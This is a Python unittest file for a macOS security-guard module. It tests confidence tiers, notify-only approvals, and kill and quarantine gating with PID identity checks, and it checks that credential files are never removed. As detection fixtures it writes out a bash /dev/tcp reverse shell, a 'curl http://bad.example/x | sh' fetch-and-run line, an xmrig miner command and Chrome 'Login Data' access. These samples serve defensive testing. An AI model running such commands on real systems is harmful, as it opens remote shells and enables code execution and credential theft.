"""Security confidence enforcement tests (v2.5 audit fix).

Verified-only kill/quarantine inside security_guard_cycle, single
hard signal = high/approval-only, kill after cross-check gate +
PID identity re-validation, credential file never a target,
protected/dev identity before bad patterns, narrowed hidden-dir
definition, security-scope crosscheck protections.
Stdlib unittest, Linux-safe, no real processes are signalled
(kill/probe are injected).
"""
import json
import os
import shutil
import signal
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "src"))
from sys_optimizer import perf_plus as pp
from sys_optimizer import intelligence as intel


class ConfidenceHarness(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.home = os.path.join(self.tmp, "home")
        os.makedirs(os.path.join(self.home, "Downloads"))
        os.makedirs(os.path.join(self.home, "Library", "LaunchAgents"))
        self.baseline = os.path.join(self.tmp, "security_baseline.json")
        self.trash = os.path.join(self.tmp, "Trash")
        self.undo = os.path.join(self.tmp, "undo")
        self.notes = []
        self.kills = []
        self.events = []
        self.now = 1797602000.0
        self.cycle([])  # baseline only, removes nothing

    def cycle(self, snapshot, cfg=None, now=None, probe=None,
              alive=False):
        return pp.security_guard_cycle(
            now=now or self.now, cfg=cfg or {}, snapshot=snapshot,
            baseline_path=self.baseline,
            notify_fn=lambda t, b: self.notes.append((t, b)),
            trash_dir=self.trash, undo_dir=self.undo,
            kill_fn=lambda pid, sig: self.kills.append((pid, sig))
            or self.events.append(("kill", pid, sig)) or True,
            alive_fn=lambda pid: alive,
            pid_probe_fn=probe, home=self.home)

    def write(self, rel, data=b"x"):
        p = os.path.join(self.home, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(data)
        return p

    def write_tmp(self, name, data=b"x"):
        p = os.path.join(self.tmp, name)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(data)
        return p

    def pending_on_disk(self):
        with open(self.baseline, encoding="utf-8") as fh:
            return json.load(fh).get("pending_approvals") or []

    @staticmethod
    def matching_probe(exe, start=None):
        return lambda pid: {"exe": exe, "start": start}


class TierTests(ConfidenceHarness):
    def test_tier_parity_with_intelligence_canonical(self):
        combos = [
            [], ["new_launch_agent"], ["dns_change", "hosts_change"],
            ["reverse_shell"], ["miner_pattern", "credential_access"],
            ["tmp_persistence", "new_launch_agent"],
            ["unsigned_plus_network", "ssh_keys_change"],
            ["new_browser_extension"],
        ]
        for signals in combos:
            mine = pp._sec_tier_from_signals(signals)
            theirs = intel.security_confidence(signals)
            self.assertEqual(mine["tier"], theirs["tier"], signals)
            self.assertEqual(mine["action"], theirs["action"], signals)
            self.assertEqual(mine["hard_signals"],
                             theirs["hard_signals"], signals)
            self.assertEqual(mine["medium_signals"],
                             theirs["medium_signals"], signals)

    def test_each_tier_from_item(self):
        low = pp.sec_confidence(
            {"kind": "app_installed", "name": "NewApp",
             "path": "/Applications/NewApp.app"}, self.home)
        self.assertEqual((low["tier"], low["action"]),
                         ("low", "record"))
        medium = pp.sec_confidence(
            {"kind": "launch_agent", "name": "com.new",
             "path": os.path.join(self.home, "Library/LaunchAgents",
                                  "com.new.plist"),
             "program": "/Applications/New.app/Contents/MacOS/new"},
            self.home)
        self.assertEqual((medium["tier"], medium["action"]),
                         ("medium", "notify"))
        high = pp.sec_confidence(
            {"kind": "process", "name": "sh", "program": "/bin/sh",
             "args": "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"},
            self.home)
        self.assertEqual((high["tier"], high["action"]),
                         ("high", "approval"))
        verified = pp.sec_confidence(
            {"kind": "launch_agent", "name": "com.evil",
             "path": os.path.join(self.home, "Library/LaunchAgents",
                                  "com.evil.plist"),
             "program": "/tmp/evil", "args": "/tmp/evil"}, self.home)
        self.assertEqual((verified["tier"], verified["action"]),
                         ("verified", "quarantine"))
        self.assertIn("tmp_persistence", verified["hard_signals"])
        self.assertIn("new_launch_agent", verified["medium_signals"])

    def test_persistence_plus_quarantined_stays_verified(self):
        conf = pp.sec_confidence(
            {"kind": "launch_agent", "name": "com.evil",
             "path": os.path.join(self.home, "Library/LaunchAgents",
                                  "com.evil.plist"),
             "program": "/tmp/evil", "quarantine": True,
             "executable": True}, self.home)
        self.assertEqual(conf["tier"], "verified")
        self.assertIn("persistence_from_risky_location",
                      conf["reasons"])
        self.assertIn("quarantined_persistence", conf["reasons"])

    def test_single_hard_signals_are_high(self):
        cases = [
            ({"kind": "process", "name": "sh", "program": "/bin/sh",
              "args": "sh -c curl http://bad.example/x | sh"},
             "curl_pipe_shell"),
            ({"kind": "process", "name": "sh", "program": "/bin/bash",
              "args": "bash -i >& /dev/tcp/203.0.113.9/4444"},
             "reverse_shell"),
            ({"kind": "process", "name": "xmrig",
              "program": "/tmp/xmrig", "args": "xmrig -o pool"},
             "crypto_miner"),
            ({"kind": "credential_access", "name": "unknownbin",
              "path": "/x/Chrome/Login Data"},
             "credential_theft_path_access"),
            ({"kind": "outbound", "name": "unknownbin",
              "program": "/tmp/unknownbin", "signed": False,
              "outbound": True},
             "unsigned_tmp_process_network"),
            ({"kind": "outbound", "name": "unknownbin",
              "program": os.path.join(self.home, ".hidden/unknownbin"),
              "signed": False, "outbound": True},
             "unsigned_tmp_process_network"),
        ]
        for item, reason in cases:
            with self.subTest(reason=reason, name=item["name"]):
                conf = pp.sec_confidence(item, self.home)
                self.assertEqual(conf["tier"], "high")
                self.assertEqual(len(conf["hard_signals"]), 1)
                self.assertEqual(pp.sec_hard_signal(item, self.home),
                                 reason)


class SingleHardNotifyOnlyTests(ConfidenceHarness):
    def assert_notify_only(self, item, probe_exe, *files):
        r = self.cycle([item],
                       probe=self.matching_probe(probe_exe))
        self.assertEqual(r["quarantined"], [])
        self.assertEqual(self.kills, [])
        for f in files:
            self.assertTrue(os.path.exists(f), f)
        self.assertEqual(len(r["approvals"]), 1)
        self.assertEqual(r["approvals"][0]["tier"], "high")
        self.assertEqual(len(r["pending_approvals"]), 1)
        self.assertEqual(len(self.pending_on_disk()), 1)
        self.assertTrue(any(a.startswith("sec_approval:")
                            for a in r["actions"]))
        self.assertTrue(self.notes)  # notified
        self.assertEqual(r["tiers"][0]["tier"], "high")
        return r

    def test_single_hard_reverse_shell_notify_only(self):
        item = {"kind": "process", "name": "sh", "pid": 4242,
                "program": "/bin/sh", "path": "/bin/sh",
                "args": "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"}
        self.assert_notify_only(item, "/bin/sh", "/bin/sh")

    def test_single_hard_curl_pipe_shell_notify_only(self):
        item = {"kind": "process", "name": "sh", "pid": 4243,
                "program": "/bin/sh", "path": "/bin/sh",
                "args": "sh -c curl http://bad.example/x | sh"}
        self.assert_notify_only(item, "/bin/sh", "/bin/sh")

    def test_single_hard_miner_notify_only(self):
        prog = self.write("Downloads/xmrig")
        item = {"kind": "process", "name": "xmrig", "pid": 4244,
                "program": prog, "path": prog, "args": "xmrig -o pool"}
        self.assert_notify_only(item, prog, prog)

    def test_single_hard_credential_access_notify_only(self):
        cred = self.write(
            "Library/Application Support/Google/Chrome/Default/"
            "Login Data", b"secret")
        prog = self.write("Downloads/unknownbin")
        item = {"kind": "credential_access", "name": "unknownbin",
                "pid": 4245, "path": cred, "program": prog}
        self.assert_notify_only(item, prog, cred, prog)

    def test_single_hard_unsigned_tmp_network_notify_only(self):
        # Program path is a /tmp location (signal semantics); the
        # file need not exist to prove notify-only: no kill, no
        # quarantine, approval recorded.
        prog = "/tmp/orbit-sec-test-unknownbin"
        item = {"kind": "outbound", "name": "unknownbin", "pid": 4246,
                "program": prog, "path": prog,
                "signed": False, "outbound": True,
                "remote": "203.0.113.9:4444"}
        self.assertEqual(pp.sec_confidence(item, self.home)["tier"],
                         "high")
        self.assert_notify_only(item, prog)

    def test_high_item_verifies_on_second_signal(self):
        prog = self.write("Downloads/xmrig")
        item = {"kind": "process", "name": "xmrig", "pid": 4247,
                "program": prog, "path": prog, "args": "xmrig -o pool"}
        r = self.cycle([item], probe=self.matching_probe(prog))
        self.assertEqual(r["quarantined"], [])
        self.assertEqual(len(r["pending_approvals"]), 1)
        # Second independent signal appears: reverse shell too.
        item2 = dict(item, args="xmrig -o pool; bash -i >& "
                                "/dev/tcp/203.0.113.9/4444")
        r = self.cycle([item2], probe=self.matching_probe(prog))
        self.assertEqual(len(r["quarantined"]), 1)
        self.assertEqual(r["quarantined"][0]["tier"], "verified")
        self.assertEqual(len(self.kills), 1)
        self.assertFalse(os.path.exists(prog))
        self.assertEqual(r["pending_approvals"], [])
        self.assertEqual(self.pending_on_disk(), [])

    def test_approval_pruned_when_item_disappears(self):
        item = {"kind": "process", "name": "sh", "pid": 4248,
                "program": "/bin/sh", "path": "/bin/sh",
                "args": "sh -c curl http://bad.example/x | sh"}
        self.cycle([item], probe=self.matching_probe("/bin/sh"))
        self.assertEqual(len(self.pending_on_disk()), 1)
        r = self.cycle([])
        self.assertEqual(r["pending_approvals"], [])
        self.assertEqual(self.pending_on_disk(), [])


class VerifiedQuarantineTests(ConfidenceHarness):
    def test_verified_persistence_kill_after_gate_then_trash(self):
        plist = self.write("Library/LaunchAgents/com.evil.plist", b"p")
        # Downloads is a risky persistence location; program file
        # is a real quarantine target alongside the plist.
        prog = self.write("Downloads/evil")
        item = {"kind": "launch_agent", "name": "com.evil",
                "path": plist, "program": prog, "args": prog,
                "pid": 5151, "pid_start": "Wed Dec 18 20:30:55 2026",
                "quarantine": True, "executable": True}
        real_gate = pp.crosscheck_removal

        def recording_gate(path, **kw):
            self.events.append(("gate", path,
                                os.path.exists(plist)))
            return real_gate(path, **kw)

        pp.crosscheck_removal = recording_gate
        try:
            r = self.cycle(
                [item],
                probe=self.matching_probe(
                    prog, "Wed Dec 18 20:30:55 2026"))
        finally:
            pp.crosscheck_removal = real_gate
        self.assertEqual(len(r["quarantined"]), 1)
        self.assertTrue(r["quarantined"][0]["terminated"])
        self.assertIsNone(r["quarantined"][0]["kill_blocked"])
        self.assertFalse(os.path.exists(plist))
        self.assertFalse(os.path.exists(prog))
        self.assertTrue(os.listdir(self.trash))
        # Order: every gate check before the kill; file still
        # present at gate time, trashed only afterwards.
        kinds = [e[0] for e in self.events]
        self.assertIn("gate", kinds)
        self.assertIn("kill", kinds)
        self.assertLess(max(i for i, k in enumerate(kinds)
                            if k == "gate"),
                        kinds.index("kill"))
        self.assertEqual(self.kills, [(5151, signal.SIGTERM)])

    def test_verified_two_hard_process_quarantines(self):
        prog = self.write("Downloads/evil")
        item = {"kind": "process", "name": "evil", "pid": 5152,
                "program": prog, "path": prog,
                "args": "xmrig -o pool; bash -i >& "
                        "/dev/tcp/203.0.113.9/4444"}
        r = self.cycle([item], probe=self.matching_probe(prog))
        self.assertEqual(len(r["quarantined"]), 1)
        self.assertEqual(set(r["quarantined"][0]["signals"]),
                         {"miner_pattern", "reverse_shell"})
        self.assertEqual(self.kills, [(5152, signal.SIGTERM)])
        self.assertFalse(os.path.exists(prog))

    def test_quarantine_cap_defers_to_approval(self):
        snap = []
        for i in range(pp.SEC_MAX_QUARANTINE_PER_CYCLE + 1):
            p = self.write(
                "Library/LaunchAgents/com.evil{}.plist".format(i),
                b"p")
            snap.append({"kind": "launch_agent",
                         "name": "com.evil{}".format(i), "path": p,
                         "program": "/tmp/evil{}".format(i),
                         "args": ""})
        r = self.cycle(snap)
        self.assertEqual(len(r["quarantined"]),
                         pp.SEC_MAX_QUARANTINE_PER_CYCLE)
        self.assertEqual(len(r["pending_approvals"]), 1)
        self.assertEqual(r["pending_approvals"][0]["why"],
                         "quarantine_cap_reached")
        self.assertEqual(self.kills, [])


class CredentialProtectionTests(ConfidenceHarness):
    def test_verified_credential_targets_program_never_file(self):
        cred = self.write(
            "Library/Application Support/Google/Chrome/Default/"
            "Login Data", b"secret")
        prog = self.write("Downloads/evil")
        # credential_access (hard) + unsigned Downloads network
        # (medium) = verified.
        item = {"kind": "credential_access", "name": "evil",
                "pid": 6161, "path": cred, "program": prog,
                "signed": False, "outbound": True}
        conf = pp.sec_confidence(item, self.home)
        self.assertEqual(conf["tier"], "verified")
        self.assertEqual(pp._sec_quarantine_targets(item, self.home),
                         [prog])
        r = self.cycle([item], probe=self.matching_probe(prog))
        self.assertEqual(len(r["quarantined"]), 1)
        self.assertTrue(os.path.exists(cred))       # never trashed
        self.assertFalse(os.path.exists(prog))      # program removed
        self.assertEqual(self.kills, [(6161, signal.SIGTERM)])
        moved_from = [m["from"] for m in r["moved"]]
        self.assertNotIn(cred, moved_from)
        self.assertIn(prog, moved_from)

    def test_credential_file_blocked_by_crosscheck(self):
        cred = self.write("Downloads/Login Data", b"secret")
        gate = pp.crosscheck_removal(
            cred, now=self.now, home=self.home, scope="security",
            security_verified=True, security_kind="process",
            open_fn=lambda p: False)
        self.assertFalse(gate["ok"])
        self.assertEqual(gate["skip_reason"],
                         "protected:credential_file")


class KillGateTests(ConfidenceHarness):
    def verified_item(self, prog, pid=7171):
        return {"kind": "process", "name": "evil", "pid": pid,
                "program": prog, "path": prog,
                "args": "xmrig -o pool; bash -i >& "
                        "/dev/tcp/203.0.113.9/4444"}

    def test_gate_failure_means_no_kill(self):
        prog = self.write("Library/Application Support/evil")
        r = self.cycle([self.verified_item(prog)],
                       probe=self.matching_probe(prog))
        self.assertEqual(self.kills, [])
        self.assertTrue(os.path.exists(prog))
        self.assertEqual(len(r["quarantined"]), 1)
        self.assertTrue(r["quarantined"][0]["blocked"])
        self.assertEqual(r["quarantined"][0]["kill_blocked"],
                         "crosscheck_blocked")
        skips = [m.get("crosscheck_skip") for m in r["moved"]]
        self.assertIn("protected:library_path", skips)
        self.assertEqual(len(r["pending_approvals"]), 1)
        self.assertEqual(r["pending_approvals"][0]["why"],
                         "verified_gate_blocked")

    def test_pid_exe_mismatch_no_kill_but_trash(self):
        prog = self.write("Downloads/evil")
        r = self.cycle(
            [self.verified_item(prog)],
            probe=self.matching_probe("/usr/bin/someone-else"))
        self.assertEqual(self.kills, [])
        self.assertEqual(r["quarantined"][0]["kill_blocked"],
                         "pid_exe_mismatch")
        self.assertFalse(os.path.exists(prog))

    def test_pid_unknown_no_kill(self):
        prog = self.write("Downloads/evil")
        r = self.cycle([self.verified_item(prog)],
                       probe=lambda pid: None)
        self.assertEqual(self.kills, [])
        self.assertEqual(r["quarantined"][0]["kill_blocked"],
                         "pid_identity_unknown")
        self.assertFalse(os.path.exists(prog))

    def test_pid_start_mismatch_no_kill(self):
        prog = self.write("Downloads/evil")
        item = self.verified_item(prog)
        item["pid_start"] = "Wed Dec 18 20:30:55 2026"
        r = self.cycle(
            [item],
            probe=self.matching_probe(prog,
                                      "Thu Dec 18 09:00:00 2025"))
        self.assertEqual(self.kills, [])
        self.assertEqual(r["quarantined"][0]["kill_blocked"],
                         "pid_start_mismatch")

    def test_sigkill_revalidates_identity(self):
        prog = self.write("Downloads/evil")
        probes = iter([{"exe": prog},
                       {"exe": "/usr/bin/someone-else"}])
        r = self.cycle([self.verified_item(prog)],
                       probe=lambda pid: next(probes), alive=True)
        self.assertEqual(self.kills, [(7171, signal.SIGTERM)])
        self.assertEqual(r["quarantined"][0]["kill_blocked"],
                         "pid_exe_mismatch")

    def test_identity_validation_units(self):
        item = {"kind": "process", "name": "evil",
                "program": "/tmp/evil",
                "pid_start": "Wed Dec  8 20:30:55 2026"}
        ok = pp._sec_validate_pid_identity(
            item, 1, lambda pid: {"exe": "evil",
                                  "start": "Wed Dec 8 20:30:55 2026"})
        self.assertTrue(ok["ok"])  # basename + whitespace tolerant
        bad = pp._sec_validate_pid_identity(
            item, 1, lambda pid: {"exe": "/tmp/evil"})
        self.assertFalse(bad["ok"])  # start unknown => fail closed


class FalsePositiveTests(ConfidenceHarness):
    def test_pattern_in_protected_or_dev_args_not_flagged(self):
        items = [
            {"kind": "process", "name": "Cursor", "pid": 11,
             "program": "/Applications/Cursor.app/Contents/MacOS/Cursor",
             "path": "/Applications/Cursor.app/Contents/MacOS/Cursor",
             "args": "cursor --test 'curl http://x | sh'"},
            {"kind": "process", "name": "python3", "pid": 12,
             "program": os.path.join(
                 self.home, "proj/.venv/bin/python3"),
             "path": os.path.join(self.home, "proj/.venv/bin/python3"),
             "args": "python3 -c \"print('curl http://x | sh')\""},
            {"kind": "process", "name": "node", "pid": 13,
             "program": os.path.join(
                 self.home, ".nvm/versions/node/v20/bin/node"),
             "path": os.path.join(
                 self.home, ".nvm/versions/node/v20/bin/node"),
             "args": "node test.js # wget http://x | bash fixture"},
            {"kind": "process", "name": "syspolicyd", "pid": 14,
             "program": "/usr/libexec/syspolicyd",
             "args": "curl http://x | sh"},
        ]
        for item in items:
            with self.subTest(name=item["name"]):
                self.assertIsNone(pp.sec_hard_signal(item, self.home))
                conf = pp.sec_confidence(item, self.home)
                self.assertNotEqual(conf["tier"], "high")
                self.assertNotEqual(conf["tier"], "verified")
        r = self.cycle(items)
        self.assertEqual(r["quarantined"], [])
        self.assertEqual(r["alerts"], [])
        self.assertEqual(self.kills, [])
        self.assertEqual(r["pending_approvals"], [])

    def test_bare_shell_pattern_still_flagged(self):
        item = {"kind": "process", "name": "sh", "pid": 15,
                "program": "/bin/sh",
                "args": "sh -c curl http://bad.example/x | sh"}
        self.assertEqual(pp.sec_hard_signal(item, self.home),
                         "curl_pipe_shell")

    def test_unsigned_dev_binary_network_is_medium(self):
        for rel in (".cargo/bin/mytool", ".cache/bin/mytool",
                    "proj/.venv/bin/mytool", ".config/mytool",
                    ".nvm/versions/node/v20/bin/mytool",
                    ".pyenv/versions/3.12/bin/mytool",
                    ".local/bin/mytool"):
            prog = os.path.join(self.home, rel)
            item = {"kind": "outbound", "name": "mytool", "pid": 21,
                    "program": prog, "path": prog, "signed": False,
                    "outbound": True, "remote": "203.0.113.9:443"}
            with self.subTest(rel=rel):
                conf = pp.sec_confidence(item, self.home)
                self.assertEqual(conf["tier"], "medium")
                self.assertIsNone(pp.sec_hard_signal(item, self.home))
        prog = self.write(".cargo/bin/mytool")
        item = {"kind": "outbound", "name": "mytool", "pid": 21,
                "program": prog, "path": prog, "signed": False,
                "outbound": True, "remote": "203.0.113.9:443"}
        r = self.cycle([item], probe=self.matching_probe(prog))
        self.assertEqual(r["quarantined"], [])
        self.assertEqual(self.kills, [])
        self.assertTrue(os.path.exists(prog))
        self.assertEqual(len(r["alerts"]), 1)
        self.assertEqual(r["alerts"][0]["tier"], "medium")
        self.assertEqual(r["pending_approvals"], [])
        self.assertTrue(self.notes)

    def test_firefox_credential_access_is_noise(self):
        cred = self.write(
            "Library/Application Support/Firefox/Profiles/x/"
            "logins.json", b"{}")
        for name in ("Firefox", "firefox", "Mozilla Firefox",
                     "Google Chrome", "Brave Browser"):
            item = {"kind": "credential_access", "name": name,
                    "pid": 31, "path": cred, "program": ""}
            with self.subTest(name=name):
                self.assertIsNone(pp.sec_hard_signal(item, self.home))
                self.assertTrue(
                    pp.sec_confidence(item, self.home)["suppressed"])
        item = {"kind": "credential_access", "name": "Firefox",
                "pid": 31, "path": cred, "program": ""}
        r = self.cycle([item])
        self.assertEqual(r["quarantined"], [])
        self.assertEqual(r["alerts"], [])
        self.assertEqual(self.kills, [])
        self.assertTrue(os.path.exists(cred))
        self.assertEqual(len(r["records"]), 1)


class MediumLowCycleTests(ConfidenceHarness):
    def test_medium_notifies_and_baselines(self):
        plist = self.write("Library/LaunchAgents/com.new.plist", b"p")
        item = {"kind": "launch_agent", "name": "com.new",
                "path": plist,
                "program": "/Applications/New.app/Contents/MacOS/new",
                "args": ""}
        r = self.cycle([item])
        self.assertEqual(len(r["alerts"]), 1)
        self.assertEqual(r["alerts"][0]["tier"], "medium")
        self.assertTrue(self.notes)
        self.assertEqual(r["quarantined"], [])
        self.assertTrue(os.path.exists(plist))
        r2 = self.cycle([item])
        self.assertEqual(r2["alerts"], [])

    def test_low_records_without_notify(self):
        item = {"kind": "app_installed", "name": "NewApp",
                "path": "/Applications/NewApp.app"}
        r = self.cycle([item])
        self.assertEqual(len(r["alerts"]), 1)
        self.assertEqual(r["alerts"][0]["tier"], "low")
        self.assertEqual(len(r["records"]), 1)
        self.assertEqual(self.notes, [])
        self.assertEqual(r["quarantined"], [])
        self.assertEqual(self.kills, [])


class CrosscheckSecurityScopeTests(ConfidenceHarness):
    def gate(self, path, verified=True, kind="process"):
        return pp.crosscheck_removal(
            path, now=self.now, home=self.home, scope="security",
            security_verified=verified, security_kind=kind,
            open_fn=lambda p: False)

    def test_unverified_security_removal_blocked(self):
        f = self.write("Downloads/evil")
        gate = self.gate(f, verified=False)
        self.assertFalse(gate["ok"])
        self.assertEqual(gate["skip_reason"],
                         "protected:unverified_security_removal")

    def test_verified_downloads_file_passes(self):
        f = self.write("Downloads/evil")
        self.assertTrue(self.gate(f)["ok"])

    def test_library_protected_except_verified_launch_plist(self):
        lib = self.write("Library/Application Support/evil")
        gate = self.gate(lib)
        self.assertFalse(gate["ok"])
        self.assertEqual(gate["skip_reason"], "protected:library_path")
        plist = self.write("Library/LaunchAgents/com.evil.plist", b"p")
        self.assertTrue(self.gate(plist, kind="launch_agent")["ok"])
        self.assertFalse(self.gate(plist, verified=False,
                                   kind="launch_agent")["ok"])
        # Exception is for the persistence plist itself, not any
        # file that happens to sit there under another kind.
        self.assertFalse(self.gate(plist, kind="process")["ok"])
        other = self.write("Library/LaunchAgents/evil", b"x")
        self.assertFalse(self.gate(other, kind="launch_agent")["ok"])

    def test_project_and_hidden_parents_protected(self):
        self.write("proj/package.json", b"{}")
        proj_file = self.write("proj/evil")
        gate = self.gate(proj_file)
        self.assertFalse(gate["ok"])
        self.assertIn("project", gate["skip_reason"])
        for rel in (".ssh/evil", ".hidden/evil", ".config/evil"):
            f = self.write(rel)
            with self.subTest(rel=rel):
                gate = self.gate(f)
                self.assertFalse(gate["ok"])
                self.assertIn("hidden", gate["skip_reason"])

    def test_protected_name_blocked(self):
        f = self.write("Downloads/safari")
        gate = self.gate(f)
        self.assertFalse(gate["ok"])
        self.assertEqual(gate["skip_reason"],
                         "protected:protected_name")


class CollectorTests(ConfidenceHarness):
    def test_credential_collector_skips_browser_resolves_program(self):
        def runner(argv, timeout=6.0):
            if argv[0] == "lsof" and "-iTCP" in argv:
                return 1, ""
            if argv[0] == "lsof":
                return 0, (
                    "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE "
                    "NAME\n"
                    "firefox 111 u 3r REG 1 1 1 /x/Firefox/logins.json\n"
                    "unknownbin 222 u 3r REG 1 1 1 "
                    "/x/Chrome/Login Data")
            if argv[0] == "ps" and "-p" in argv:
                return 0, "Wed Dec 18 20:30:55 2026 /tmp/evil"
            if argv[0] == "ps":
                return 0, ""
            return 1, ""
        items = pp.collect_security_snapshot(home=self.home,
                                             runner=runner,
                                             heavy=False)
        cred = [i for i in items if i["kind"] == "credential_access"]
        self.assertEqual(len(cred), 1)
        self.assertEqual(cred[0]["name"], "unknownbin")
        self.assertEqual(cred[0]["program"], "/tmp/evil")
        self.assertEqual(cred[0]["pid_start"],
                         "Wed Dec 18 20:30:55 2026")
        self.assertTrue(cred[0]["path"].endswith("Login Data"))

    def test_ps_lstart_captured_for_pattern_process(self):
        def runner(argv, timeout=6.0):
            if argv[0] == "ps":
                return 0, ("999 Wed Dec 18 20:30:55 2026 "
                           "/bin/sh -c curl http://bad.example/x | sh")
            return 1, ""
        items = pp._collect_security_snapshot_base(home=self.home,
                                                   runner=runner)
        procs = [i for i in items if i.get("pid") == 999]
        self.assertEqual(len(procs), 1)
        self.assertEqual(procs[0]["pid_start"],
                         "Wed Dec 18 20:30:55 2026")
        self.assertEqual(pp.sec_hard_signal(procs[0], self.home),
                         "curl_pipe_shell")


if __name__ == "__main__":
    unittest.main()
